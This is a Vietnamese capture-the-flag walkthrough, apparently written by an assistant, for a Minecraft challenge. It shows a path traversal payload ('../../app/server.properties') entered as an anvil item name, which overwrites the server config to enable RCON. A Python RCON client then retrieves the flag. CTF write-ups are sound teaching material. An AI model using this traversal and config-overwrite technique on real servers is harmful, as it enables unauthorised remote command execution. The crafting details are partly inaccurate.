Dựa vào log bạn cung cấp, shell SSH này thực chất đóng vai trò là một **Jump-host (máy trạm trung gian)**. Cú pháp SSH bạn dùng có tham số `-L 25565:localhost:25565`, nghĩa là nó đã **Port-Forward (chuyển tiếp cổng)** Minecraft server từ trong pod CTF về máy tính cá nhân của bạn ở cổng `25565`. 

Tên của thử thách là **"Path of the Blacksmith" (Con đường của Thợ Rèn)** là một gợi ý cực kỳ quan trọng cho cách khai thác lỗ hổng này: **Bạn phải chơi Minecraft và sử dụng cái Đe (Anvil) để hack server!**

Dưới đây là phân tích lỗ hổng và các bước thực hành từng bước để bạn lấy cờ.

---

### 1. Phân tích lỗ hổng (Vulnerability)
Plugin `backup_manager-0.1.jar` có một lỗ hổng **Path Traversal** rất nguy hiểm trong hàm `/backup store`.
- Khi nó quét hành trang (Inventory) của bạn, nó sẽ lấy tên của vật phẩm (được đổi qua Anvil) làm tên file sao lưu.
- Lập trình viên cố gắng lấy tựa đề của Sách (Book Title) thay cho tên vật phẩm, nhưng họ code lỗi: Biến `fullPath` đã được chốt từ trước bằng tên Anvil (`customName`), nên tựa đề sách bị bỏ qua hoàn toàn.
- Nếu bạn đổi tên một cuốn sách trong Anvil thành chuỗi chứa `../../`, bạn có thể thoát ra khỏi thư mục sao lưu và ghi đè bất kỳ file nào trên server. Nội dung ghi vào file chính là các trang sách!

Chúng ta sẽ đổi tên sách để ghi đè file cấu hình `/app/server.properties`, biến server thành một server có bật tính năng **RCON** (thực thi mã từ xa) để lấy cờ.

### 2. Các bước Exploit chi tiết

**Bước 1: Giữ nguyên cửa sổ SSH**
Đừng đóng cửa sổ SSH. Nó đang duy trì kết nối mạng cho bạn. (Bạn có thể gõ `cat /app/flag.txt` thử xem có ra cờ luôn không, nhưng thường các giải CTF sẽ giấu nó ở container khác, nên ta cứ theo đúng kịch bản).

**Bước 2: Vào game Minecraft**
- Mở game Minecraft bản **1.21.10** (có thể dùng TLauncher hoặc client thuốc vì server cấu hình `online-mode=false`).
- Vào Multiplayer -> Direct Connect -> Địa chỉ: `localhost:25565` và tham gia vào server.

**Bước 3: Hóa thân thành "Thợ Rèn" (Mất khoảng 10-15 phút)**
Bạn đang ở chế độ Sinh tồn. Hãy đi chặt cây, đào đá, và thu thập các nguyên liệu sau:
1. **31 thỏi sắt (Iron Ingots)** để chế tạo 1 cái **Đe (Anvil)**. (Gồm 3 khối sắt và 4 thỏi sắt).
2. Chế tạo 1 cuốn **Book and Quill (Sách và Bút lông)** bằng:
   - 1 Mía (thành Giấy)
   - 1 Da Bò (Leather)
   - 1 Túi Mực (từ con Mực - Squid)
   - 1 Lông Gà (Feather)

**Bước 4: Viết Payload vào Sách**
- Cầm quyển Book & Quill lên, ấn chuột phải để viết. Ở **trang 1**, viết y hệt 4 dòng sau:
```properties
online-mode=false
enable-rcon=true
rcon.password=ctf
rcon.port=25575
```
- **LƯU Ý CỰC KỲ QUAN TRỌNG:** Viết xong thì nhấn **Done (Xong)** để đóng sách lại. **TUYỆT ĐỐI KHÔNG ẤN SIGN (KÝ TÊN)**.

**Bước 5: Đổi tên sách bằng Đe (The Blacksmith)**
- Đặt cái Anvil xuống đất, bỏ cuốn sách vào.
- Xóa tên cũ và đổi tên nó chính xác thành đoạn sau:
```text
../../../../../../../../app/server.properties
```
- Lấy cuốn sách ra (tốn 1 cấp độ kinh nghiệm - XP).

**Bước 6: Kích hoạt Lỗ hổng**
- Cất các đồ vật linh tinh đi, chỉ cầm cuốn sách vừa đổi tên trong hành trang.
- Mở chat trong game và gõ lệnh:
`/backup store`
*(Lúc này plugin đã dính bẫy và ghi đè toàn bộ file `server.properties` trên server bằng nội dung trang sách của bạn).*
- Kế tiếp, gõ lệnh khởi động lại server (Admin đã cấp sẵn quyền cho lệnh này):
`/restart`

**Bước 7: Lấy Flag qua RCON**
Server sẽ văng ra và tự khởi động lại. Trong lúc chờ khoảng 1 phút, bạn quay lại cửa sổ **SSH Ubuntu** của bạn. Hãy tạo một đoạn mã Python nhỏ để gọi RCON và lấy cờ:

```bash
cat << 'EOF' > rcon.py
import socket
import struct

def rcon_command(host, port, password, command):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((host, port))
        def send_packet(req_id, pkt_type, payload):
            body = payload.encode('utf-8') + b'\x00\x00'
            header = struct.pack('<ii', req_id, pkt_type)
            packet = header + body
            s.sendall(struct.pack('<i', len(packet)) + packet)
            resp_len = struct.unpack('<i', s.recv(4))[0]
            resp_data = s.recv(resp_len)
            return resp_data[8:-2].decode('utf-8')

        send_packet(1, 3, password)
        print("FLAG:", send_packet(2, 2, command))

rcon_command('127.0.0.1', 25575, 'ctf', 'flag')
EOF
```

```bash
python3 rcon.py
```
Vì RCON có đặc quyền là `ConsoleCommandSender`, lệnh `/flag` sẽ đi thẳng vào plugin và nhả ra nội dung file `flag.txt` cho bạn. Chúc bạn thành công lụm First Blood!